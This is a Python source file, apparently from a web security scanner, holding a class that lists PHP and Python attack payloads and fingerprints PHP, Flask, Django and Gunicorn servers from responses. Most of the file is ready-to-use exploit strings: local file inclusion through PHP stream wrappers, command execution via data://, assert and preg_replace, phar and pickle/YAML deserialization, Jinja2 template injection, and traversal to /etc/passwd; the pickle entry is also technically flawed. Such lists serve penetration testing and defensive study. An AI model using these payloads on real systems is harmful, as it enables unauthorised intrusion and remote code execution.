import re
from typing import Dict, List, Any


class PHPPythonExploits:
    """PHP and Python specific attack exploits."""

    def generate_php_payloads(self) -> List[Dict]:
        return [
            {'name': 'PHP Type Juggling', 'payload': "password: 0e99999 (equals 0e12345 due to loose ==)", 'severity': 'HIGH', 'type': 'php'},
            {'name': 'PHP LFI php://filter', 'payload': '?page=php://filter/convert.base64-encode/resource=index.php', 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP LFI php://input', 'payload': '?page=php://input (POST body: <?php system("id"); ?>)', 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP data:// wrapper', 'payload': '?page=data://text/plain,<?php system("id"); ?>', 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP phar:// deserialization', 'payload': '?file=phar://uploads/shell.jpg/test.txt', 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP disable_functions bypass', 'payload': 'Use LD_PRELOAD, mail(), error_log(), or putenv()', 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP session fixation', 'payload': '?PHPSESSID=attacker_session_id', 'severity': 'HIGH', 'type': 'php'},
            {'name': 'PHP preg_replace RCE', 'payload': "preg_replace('/.*/e', 'system(\"id\")', '')", 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP assert injection', 'payload': "assert('system(\"id\")')", 'severity': 'CRITICAL', 'type': 'php'},
            {'name': 'PHP unserialize POP chain', 'payload': 'Craft serialized object with __destruct/__wakeup magic methods', 'severity': 'CRITICAL', 'type': 'php'},
        ]

    def generate_python_payloads(self) -> List[Dict]:
        return [
            {'name': 'Python pickle RCE', 'payload': "import pickle, os; pickle.dumps(os.system('id'))", 'severity': 'CRITICAL', 'type': 'python'},
            {'name': 'Python YAML RCE', 'payload': "!!python/object/apply:os.system ['id']", 'severity': 'CRITICAL', 'type': 'python'},
            {'name': 'Python eval injection', 'payload': "__import__('os').system('id')", 'severity': 'CRITICAL', 'type': 'python'},
            {'name': 'Python exec injection', 'payload': "exec('__import__(\"os\").system(\"id\")')", 'severity': 'CRITICAL', 'type': 'python'},
            {'name': 'Python os.path.join traversal', 'payload': "os.path.join('/safe', '../../etc/passwd') = '/safe/../../etc/passwd'", 'severity': 'HIGH', 'type': 'python'},
            {'name': 'Werkzeug debugger RCE', 'payload': 'Access /console and enter debugger PIN', 'severity': 'CRITICAL', 'type': 'python'},
            {'name': 'Django debug mode', 'payload': 'Access /__debug__/ and view SQL queries', 'severity': 'HIGH', 'type': 'python'},
            {'name': 'Flask config exposure', 'payload': 'Access /config or {{config.items()}} via SSTI', 'severity': 'HIGH', 'type': 'python'},
            {'name': 'Python format string', 'payload': "'{0.__class__.__bases__[0].__subclasses__()}'", 'severity': 'HIGH', 'type': 'python'},
            {'name': 'Python Jinja2 SSTI RCE', 'payload': "{{lipsum.__globals__['os'].popen('id').read()}}", 'severity': 'CRITICAL', 'type': 'python'},
        ]

    def detect_php_indicators(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        if 'php' in h.get('x-powered-by', '').lower():
            findings.append({'type': 'php_detected', 'severity': 'LOW', 'detail': 'PHP detected via X-Powered-By', 'confidence': 0.9})
        if '.php' in body.lower()[:2000]:
            findings.append({'type': 'php_detected', 'severity': 'LOW', 'detail': 'PHP file references in body', 'confidence': 0.7})
        if 'phpsessid' in str(h).lower():
            findings.append({'type': 'php_session', 'severity': 'LOW', 'detail': 'PHPSESSID cookie detected', 'confidence': 0.9})
        return findings

    def detect_python_indicators(self, body: str, headers: Dict) -> List[Dict]:
        findings = []
        h = {k.lower(): v for k, v in headers.items()}
        if 'werkzeug' in h.get('server', '').lower():
            findings.append({'type': 'python_flask', 'severity': 'LOW', 'detail': 'Flask/Werkzeug detected', 'confidence': 0.9})
        if 'django' in body.lower()[:2000] or 'csrfmiddlewaretoken' in body.lower():
            findings.append({'type': 'python_django', 'severity': 'LOW', 'detail': 'Django detected', 'confidence': 0.8})
        if 'gunicorn' in h.get('server', '').lower():
            findings.append({'type': 'python_gunicorn', 'severity': 'LOW', 'detail': 'Gunicorn (Python) detected', 'confidence': 0.8})
        return findings
